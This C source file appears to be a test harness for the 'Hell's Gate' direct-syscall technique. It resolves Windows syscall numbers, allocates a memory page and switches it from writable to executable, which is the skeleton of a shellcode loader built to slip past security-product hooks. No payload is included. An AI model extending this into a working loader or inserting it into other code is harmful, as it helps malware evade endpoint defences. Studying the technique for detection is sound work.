#include <stdio.h>
#include "hellsgate.h"

int main(void) {
    VX_TABLE Table;
    NTSTATUS status;
    PVOID    pAlloc;
    SIZE_T   szAlloc;
    ULONG    ulOldProt;

    ZeroMemory(&Table, sizeof(Table));

    if (!InitVxTable(&Table)) {
        printf("[-] InitVxTable failed\n");
        return 1;
    }

    printf("[+] SSNs resolved from disk:\n");
    printf("    NtAllocateVirtualMemory : 0x%04X\n", Table.NtAllocateVirtualMemory.wSystemCall);
    printf("    NtProtectVirtualMemory  : 0x%04X\n", Table.NtProtectVirtualMemory.wSystemCall);
    printf("    NtCreateThreadEx        : 0x%04X\n", Table.NtCreateThreadEx.wSystemCall);
    printf("    NtWaitForSingleObject   : 0x%04X\n", Table.NtWaitForSingleObject.wSystemCall);
    printf("\n");

    /* ── 2. NtAllocateVirtualMemory ──────────────────────────────── */
    pAlloc  = NULL;
    szAlloc = 0x1000;

    HellsGate(Table.NtAllocateVirtualMemory.wSystemCall);
    status = HellDescent(
        GetCurrentProcess(),    /* ProcessHandle */
        &pAlloc,                /* BaseAddress   */
        0,                      /* ZeroBits      */
        &szAlloc,               /* RegionSize    */
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    if (!NT_SUCCESS(status)) {
        printf("[-] NtAllocateVirtualMemory FAILED: 0x%08X\n", status);
        return 1;
    }
    printf("[+] NtAllocateVirtualMemory OK -> %p (RW)\n", pAlloc);

    /* ── 3. NtProtectVirtualMemory — RW -> RX ────────────────────── */
    HellsGate(Table.NtProtectVirtualMemory.wSystemCall);
    status = HellDescent(
        GetCurrentProcess(),    /* ProcessHandle        */
        &pAlloc,                /* BaseAddress          */
        &szAlloc,               /* NumberOfBytesToProtect */
        PAGE_EXECUTE_READ,      /* NewAccessProtection  */
        &ulOldProt              /* OldAccessProtection  */
    );

    if (!NT_SUCCESS(status)) {
        printf("[-] NtProtectVirtualMemory FAILED: 0x%08X\n", status);
        return 1;
    }
    printf("[+] NtProtectVirtualMemory OK -> %p (RX)\n", pAlloc);


    return 0;
}
